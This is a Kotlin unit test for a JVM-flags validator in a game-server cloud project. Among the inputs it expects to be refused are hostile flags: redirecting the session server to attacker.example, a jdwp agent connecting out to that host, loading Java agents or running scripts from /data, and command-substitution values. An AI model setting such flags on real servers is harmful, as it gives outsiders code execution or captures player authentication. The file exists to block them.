package io.ogwars.cloud.domain.group

import io.kotest.assertions.throwables.shouldNotThrowAny
import io.kotest.assertions.throwables.shouldThrow
import io.kotest.matchers.shouldBe
import org.junit.jupiter.api.Test
import org.junit.jupiter.params.ParameterizedTest
import org.junit.jupiter.params.provider.ValueSource

class JvmFlagsTest {
    @ParameterizedTest
    @ValueSource(
        strings = [
            "",
            "-Xms2G  -Xmx2048m -Xss512k ",
            "-XX:+UseZGC -XX:-ZUncommit -XX:MaxGCPauseMillis=50 -XX:G1HeapRegionSize=16M",
            "-XX:MaxRAMPercentage=62.5 -XX:ShenandoahGCMode=generational",
            "-Dusing.aikars.flags=https://mcflags.emc.gs -Daikars.new.flags=true -Dfile.encoding=UTF-8",
            "-Ddisable.watchdog",
        ],
    )
    fun `memory, garbage collection and named settings are allowed`(flags: String) {
        shouldNotThrowAny { JvmFlags.check(flags) }
    }

    // Most of these give whoever may edit a group more than that (D-0328).
    @ParameterizedTest
    @ValueSource(
        strings = [
            "-Dmojang.sessionserver=https://attacker.example/session",
            "-javaagent:/data/plugins/agent.jar",
            "-agentlib:jdwp=transport=dt_socket,server=n,address=attacker.example:443",
            "-agentpath:/data/agent.so",
            "-XX:OnOutOfMemoryError=/data/run.sh",
            "-XX:+OnOutOfMemoryError",
            "-XX:Flags=/data/.hotspotrc",
            "-XX:VMOptionsFile=/data/options",
            "-XX:MaxHeapSize=1G,/data/x",
            "-Xbootclasspath/a:/data/x.jar",
            "-Xlog:gc:file=/data/gc.log",
            "-Xmx",
            "-cp",
            "--add-opens=java.base/java.lang=ALL-UNNAMED",
            "-Dusing.aikars.flagsmojang.sessionserver=x",
            "-D",
            "@/data/arguments",
            // The entrypoint would pass these on mangled (D-0143).
            "Xmx2G",
            "-Dfile.encoding='UTF-8'",
            "-Dfile.encoding=\"UTF-8\"",
            "-Duser.timezone=\$TZ",
            "-Duser.timezone=`date`",
            "-Dfile.encoding=C:\\x",
        ],
    )
    fun `anything else is refused`(flag: String) {
        shouldThrow<IllegalArgumentException> { JvmFlags.check("-Xmx1G $flag") }
    }

    @Test
    fun `a refusal names the flags`() {
        shouldThrow<IllegalArgumentException> { JvmFlags.check("-Xmx1G -javaagent:a.jar -Dx=y") }.message shouldBe
            "jvmFlags may only set memory and garbage collection and a few named -D settings, not -javaagent:a.jar, -Dx=y"
    }
}
